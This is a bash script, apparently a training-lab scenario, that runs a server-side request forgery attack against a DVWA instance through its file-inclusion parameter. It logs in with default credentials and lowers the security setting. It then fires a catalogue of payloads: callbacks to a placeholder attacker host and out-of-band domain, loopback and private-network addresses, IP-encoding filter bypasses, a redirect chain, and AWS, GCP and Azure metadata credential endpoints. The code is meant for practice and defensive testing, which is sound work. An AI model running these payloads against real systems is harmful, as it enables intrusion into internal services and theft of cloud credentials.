#!/usr/bin/env bash
# Scenario 07 — SSRF attack (training target only)
# Uses DVWA's File Inclusion endpoint (?page=<url>) as the SSRF-capable vector:
# at low security with allow_url_include on, the server performs a remote fetch.
# Set TARGET to your DVWA base URL before running. Placeholders only.
# Run only against your own isolated DVWA.
TARGET="http://TARGET_IP/dvwa"
ATTACKER_HOST="${ATTACKER_HOST:-ATTACKER_HOST}"   # your listener, for outbound/OOB confirmation
OOB_DOMAIN="${OOB_DOMAIN:-OOB_DOMAIN}"            # your DNS/HTTP out-of-band domain
FI="$TARGET/vulnerabilities/fi/"
J="$(mktemp)"
LOG="ssrf-payloads.log"

# 0) Authenticate, then set the security level to low (stored server-side in the
#    session — a 'security=low' cookie alone does NOT change it).
T=$(curl -s -c "$J" "$TARGET/login.php" | grep -oP "user_token' value='\K[0-9a-f]+")
curl -s -b "$J" -c "$J" --data-urlencode "username=admin" --data-urlencode "password=password" \
  --data-urlencode "user_token=$T" --data "Login=Login" "$TARGET/login.php" -o /dev/null -L
S=$(curl -s -b "$J" -c "$J" "$TARGET/security.php" | grep -oP "user_token' value='\K[0-9a-f]+")
curl -s -b "$J" -c "$J" --data "security=low" --data "seclev_submit=Submit" \
  --data-urlencode "user_token=$S" "$TARGET/security.php" -o /dev/null -L

# send <label> <ssrf-url> : fetch page=<url> and log the payload + status/length.
send() {
  local label="$1" url="$2" res
  res=$(curl -s -o /dev/null -w "%{http_code} %{size_download}b" -G \
        -b "$J" --data-urlencode "page=$url" "$FI")
  printf '[%s] %-26s -> %s  page=%s\n' "$(date -u +%H:%M:%S)" "$label" "$res" "$url" | tee -a "$LOG"
}

# 1) Basic / outbound SSRF — prove the server fetches an attacker-controlled URL.
#    Confirmation = an inbound hit on your listener for /ssrf-canary.
echo "[*] Class 1: basic / outbound" | tee -a "$LOG"
send "outbound-http"   "http://$ATTACKER_HOST/ssrf-canary"
send "outbound-https"  "https://$ATTACKER_HOST/ssrf-canary"

# 2) Internal-service access — loopback, RFC1918, and filter-bypass forms.
echo "[*] Class 2: internal-service access" | tee -a "$LOG"
send "loopback"        "http://127.0.0.1/"
send "loopback-admin"  "http://127.0.0.1:8080/admin"
send "localhost"       "http://localhost/"
send "rfc1918-10"      "http://10.0.0.5/"
send "rfc1918-192"     "http://192.168.1.1/"
send "rfc1918-172"     "http://172.16.0.1/"
send "bypass-decimal"  "http://2130706433/"     # 127.0.0.1 as a 32-bit integer
send "bypass-short"    "http://127.1/"
send "bypass-ipv6"     "http://[::1]/"
send "bypass-0000"     "http://0.0.0.0/"

# 3) Cloud metadata (T1552.005) — highest impact. A 200 proves the server reached
#    metadata. DO NOT exfiltrate or reuse any credentials returned.
echo "[*] Class 3: cloud metadata (T1552.005)" | tee -a "$LOG"
send "aws-meta-root"   "http://169.254.169.254/latest/meta-data/"
send "aws-iam-creds"   "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
send "aws-meta-dec"    "http://2852039166/latest/meta-data/"   # 169.254.169.254 as int
send "gcp-meta"        "http://metadata.google.internal/computeMetadata/v1/"
send "azure-meta"      "http://169.254.169.254/metadata/instance?api-version=2021-02-01"

# 4) Blind / OOB — when nothing is reflected, confirm via DNS/HTTP callback to YOUR
#    OOB domain (unique token per request), and via a redirect that defeats naive
#    first-hop allow-lists.
echo "[*] Class 4: blind / OOB" | tee -a "$LOG"
TOK="$(date +%s)"
send "oob-http"        "http://$TOK.$OOB_DOMAIN/"
send "oob-dns"         "http://$TOK-dns.$OOB_DOMAIN/"
send "oob-redirect"    "http://$ATTACKER_HOST/redirect?to=http://169.254.169.254/latest/meta-data/"

echo "[*] Done. Review $LOG and your OOB listener for callbacks." | tee -a "$LOG"
echo "[*] Sanitize logs (ATTACKER_IP / strip real internals) before committing." | tee -a "$LOG"
rm -f "$J"
